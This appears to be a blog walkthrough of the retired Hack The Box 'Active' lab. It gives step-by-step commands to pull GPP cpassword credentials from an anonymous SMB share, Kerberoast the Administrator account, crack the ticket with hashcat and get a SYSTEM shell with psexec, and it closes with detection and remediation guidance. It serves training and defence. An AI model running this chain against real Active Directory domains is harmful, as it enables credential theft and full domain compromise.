---
title: "Active — Hack The Box AD Walkthrough"
description: "Complete Active Directory walkthrough of HTB Active: anonymous SMB enumeration of the Replication share, decrypting legacy GPP Groups.xml credentials (MS14-025), Kerberoasting the Administrator SPN, and achieving SYSTEM access via psexec."
pubDate: 2026-07-21
platform: "Hack The Box"
os: "Windows"
difficulty: "Easy"
category: "Active Directory"
order: 2
tags: ["htb", "active-directory", "gpp", "kerberoasting", "smb", "psexec"]
---

## 1. Introduction

**Active** is a foundational Active Directory lab illustrating two enterprise misconfigurations that persist in internal assessments: **legacy Group Policy Preferences (GPP) credentials** exposed on readable SMB shares (MS14-025), and **Kerberoasting against a privileged account carrying a Service Principal Name (SPN)**.

Neither step requires a memory corruption exploit or kernel bug. A single unauthenticated SMB share discloses a domain service account, and a single SPN attached to the built-in `Administrator` account lets any authenticated user request an encrypted Kerberos ticket and recover the Domain Admin password offline.

---

## 2. Complete Attack Chain

```text
Unauthenticated Attacker
          |
          v
  SMB Null Session (:445)
   Replication Share (READ)
          |
          v
  Groups.xml (GPP cpassword / MS14-025)
   gpp-decrypt -> svc_tgs
          |
          v
  Kerberoasting (GetUserSPNs.py)
   TGS-REP (etype 23) for Administrator SPN
          |
          v
  Hashcat Mode 13100 (Offline Crack)
   Cleartext Admin Password
          |
          v
  impacket-psexec -> SYSTEM / DA
```

---

## 3. Reconnaissance

Start with a full TCP port scan and targeted service/script enumeration:

```bash
sudo nmap -sC -sV -p- --min-rate 1500 <TARGET_IP> -oA nmap/active
```

| Flag | Purpose |
|---|---|
| `-sC` | Run default NSE discovery and safe enumeration scripts |
| `-sV` | Probe open ports for exact service and version banners |
| `-p-` | Scan all 65,535 TCP ports instead of only the top 1,000 |
| `--min-rate 1500` | Send at least 1,500 packets/sec to finish full scans quickly in lab networks |
| `-oA nmap/active` | Save output in normal (`.nmap`), XML (`.xml`), and grepable (`.gnmap`) formats |

Key open ports:

```text
53/tcp    open  domain        Microsoft DNS 6.1.7601 (Windows Server 2008 R2 SP1)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows AD LDAP (Domain: active.htb)
445/tcp   open  microsoft-ds  SMB (Message signing enabled and required)
464/tcp   open  kpasswd5
3268/tcp  open  ldap          Global Catalog
```

Whenever **53 (DNS), 88 (Kerberos), 389 (LDAP), and 445 (SMB)** appear together on a single host, you are looking at a **Domain Controller**. Notice also that SMB signing is **enabled and required**, which rules out classic NTLM relay against this DC directly.

Add the domain and DC hostname to `/etc/hosts`—Kerberos SPN resolution relies on DNS hostnames rather than raw IP addresses:

```bash
echo "<TARGET_IP> active.htb dc.active.htb" | sudo tee -a /etc/hosts
```

---

## 4. SMB Enumeration & GPP Credential Discovery

### How Anonymous SMB Access Works

When an SMB server allows **null sessions** (empty username and password) or guest authentication, clients can bind to `IPC$` and list shares or even mount misconfigured file shares without domain credentials. Custom replication shares created to mirror `SYSVOL` often inherit overly permissive share ACLs or NTFS read permissions for `Everyone` / `Authenticated Users`.

Check for anonymous share listing with `smbclient`:

```bash
smbclient -L //<TARGET_IP> -N
```

- `-L`: list available shares on the target host.
- `-N`: suppress password prompt (attempt a null session).

This returns standard shares plus a non-default share named **`Replication`**:

```text
Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
NETLOGON        Disk      Logon server share
Replication     Disk
SYSVOL          Disk      Logon server share
Users           Disk
```

Verify effective permissions with `smbmap`:

```bash
smbmap -H <TARGET_IP>
```

`Replication` allows **READ ONLY** anonymous access. Recursively listing its contents reveals a standard Group Policy hierarchy—including **`Groups.xml`**:

```bash
smbmap -H <TARGET_IP> -r Replication/active.htb --depth 5 -A Groups.xml -q
```

Or mirror the share locally with `smbclient` for offline grepping:

```bash
smbclient //<TARGET_IP>/Replication -N -c 'recurse ON; prompt OFF; mget *'
grep -rn "cpassword" .
```

Inspecting `active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml` reveals a `cpassword` attribute for **`active.htb\SVC_TGS`**:

```xml
<User name="active.htb\SVC_TGS" ...>
  <Properties cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
              userName="active.htb\SVC_TGS" />
</User>
```

### Why `cpassword` Is Completely Broken (MS14-025)

Group Policy Preferences originally encrypted passwords in XML files (`Groups.xml`, `Services.xml`, `ScheduledTasks.xml`, `DataSources.xml`, `Printers.xml`, `Drives.xml`) using **AES-256-CBC** with a **static, publicly documented 32-byte key** published on MSDN (`4e 99 06 e8 fc b6 6c c9 fa f4 93 10 62 0f fe e8 f4 96 e8 06 cc 05 79 90 20 9b 09 a4 33 b6 6c 1b`). Because the key is identical across every Active Directory deployment on Earth, `cpassword` provides zero confidentiality against anyone who can read the XML file.

Decrypt it instantly with `gpp-decrypt`:

```bash
gpp-decrypt edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ
```

Decrypted credentials:

```text
active.htb\svc_tgs : GPPstillStandingStrong2k18
```

*(Note: Microsoft released **MS14-025** / KB2962486 to stop Group Policy Management Console from saving new `cpassword` values, but it does **not** retroactively delete existing XML files from `SYSVOL` or custom backup/replication shares.)*

---

## 5. Authenticated Enumeration as `svc_tgs`

With valid domain credentials, re-check SMB shares and enumerate domain users:

```bash
nxc smb <TARGET_IP> -u svc_tgs -p 'GPPstillStandingStrong2k18' --shares
impacket-GetADUsers -all active.htb/svc_tgs:'GPPstillStandingStrong2k18' -dc-ip <TARGET_IP>
```

`svc_tgs` now has `READ ONLY` access to `NETLOGON`, `SYSVOL`, `Replication`, and **`Users`**—which grants access to `user.txt` inside `Users\SVC_TGS\Desktop\user.txt`:

```bash
smbclient //<TARGET_IP>/Users -U 'active.htb\svc_tgs%GPPstillStandingStrong2k18' \
  -c 'get SVC_TGS/Desktop/user.txt'
```

---

## 6. Privilege Escalation: Kerberoasting `Administrator`

### Internal Mechanism: Why Any User Can Request a Service Ticket

In Kerberos (RFC 4120), authentication proceeds in two phases:
1. **AS Exchange (`AS-REQ` / `AS-REP`)**: The client proves its identity to the KDC and receives a Ticket Granting Ticket (TGT).
2. **TGS Exchange (`TGS-REQ` / `TGS-REP`)**: The client presents its TGT and asks the KDC for a service ticket (ST) targeting a specific **Service Principal Name (SPN)** (`service/host`).

To allow the target service to validate the ticket without contacting the DC on every request, the KDC encrypts the ticket's `enc-part` using the **service account's long-term secret key** (NTLM hash for RC4 `etype 23`, or AES key for `etype 17/18`). The KDC does **not** verify whether the requesting user actually has permission to use the service—it assumes the service itself will enforce authorization later.

As a result, any authenticated domain user can request a TGS for any account that has a non-empty `servicePrincipalName` LDAP attribute, export the encrypted ticket blob, and run offline password cracking with zero additional traffic to the DC.

### Requesting and Cracking the Ticket

Run Impacket's `GetUserSPNs.py`:

```bash
impacket-GetUserSPNs active.htb/svc_tgs:'GPPstillStandingStrong2k18' \
  -dc-ip <TARGET_IP> -request -outputfile admin_tgs.hash
```

| Flag | Purpose |
|---|---|
| `-dc-ip <TARGET_IP>` | Target the DC directly for LDAP SPN discovery and Kerberos KDC requests |
| `-request` | Actually send `TGS-REQ` packets for discovered SPNs and retrieve encrypted tickets |
| `-outputfile admin_tgs.hash` | Write crackable ticket hashes in Hashcat format |

The query shows that **`Administrator`** itself has an SPN (`active/CIFS:445`) attached to it! Because this environment supports RC4 (`etype 23`, Hashcat mode `13100`), the ticket is immediately exported in `$krb5tgs$23$*...` format.

Crack the ticket offline:

```bash
hashcat -m 13100 admin_tgs.hash /usr/share/wordlists/rockyou.txt -O
```

- `-m 13100`: Kerberos 5, `etype 23`, TGS-REP.
- `-O`: enable optimized kernels (faster for passwords up to 31 characters).

Recovered credentials:

```text
active.htb\Administrator : <CRACKED_ADMIN_PASSWORD>
```

*(On the retired HTB Active lab, this resolves via `rockyou.txt` to the classic Administrator password `Ticketmaster1968`.)*

---

## 7. Domain Admin Access via `psexec`

With cleartext Domain Administrator credentials and TCP `445` open, spawn a `SYSTEM` shell on the Domain Controller:

```bash
impacket-psexec active.htb/Administrator:'Ticketmaster1968'@<TARGET_IP>
```

Internally, `impacket-psexec` authenticates over SMB, uploads a randomized executable service binary to `ADMIN$`, connects to the Service Control Manager (`\pipe\svcctl`) over RPC, creates and starts a Windows service running as `NT AUTHORITY\SYSTEM`, and bridges `stdin`/`stdout`/`stderr` over named pipes.

Inside the shell (`C:\Windows\system32>`), read `root.txt` from `C:\Users\Administrator\Desktop\root.txt`.

---

## 8. Detection & Defensive Remediation

| Stage | Relevant Telemetry / Event IDs | Mitigation |
|---|---|---|
| Anonymous SMB enumeration | Windows Security `5140` / `5145` (share access from `ANONYMOUS LOGON`) | Disable null sessions (`RestrictAnonymous` = 2) and audit share ACLs on non-default shares like `Replication` |
| GPP `cpassword` files | File read events on `*.xml` under `SYSVOL` / `Replication` | Audit and delete all legacy `cpassword` attributes (`Groups.xml`, `Services.xml`, `ScheduledTasks.xml`, `Drives.xml`, `Printers.xml`, `DataSources.xml`); migrate to **gMSA** or **Windows LAPS** |
| Kerberoasting | Windows Security **`4769`** with `Ticket Encryption Type: 0x17` (RC4) for privileged or unexpected SPNs, or high-volume requests from one host | Remove SPNs from human admin accounts (`Administrator`, Domain Admins); enforce AES-only Kerberos (`etype 17/18`) and 25+ char passwords / gMSAs for service accounts |
| `psexec` lateral execution | System **`7045`** / Security **`4697`** (new service creation), Sysmon Event ID **`17`/`18`** (named pipes), **`11`** (service binary written to `ADMIN$`) | Restrict Domain Admin interactive/remote logons via Tier-0 PAWs and monitor unexpected service binaries on DCs |

---

## 9. References

- Microsoft Security Bulletin **MS14-025** — *Vulnerability in Group Policy Preferences Could Allow Elevation of Privilege* (KB2962486)
- **RFC 4120** — *The Kerberos Network Authentication Service (V5)*
- **RFC 4757** — *The RC4-HMAC Kerberos Encryption Types Used by Microsoft Windows*
- MITRE ATT&CK **T1552.006** — *Unsecured Credentials: Group Policy Preferences*
- MITRE ATT&CK **T1558.003** — *Steal or Forge Kerberos Tickets: Kerberoasting*
- MITRE ATT&CK **T1021.002** — *Remote Services: SMB/Windows Admin Shares*
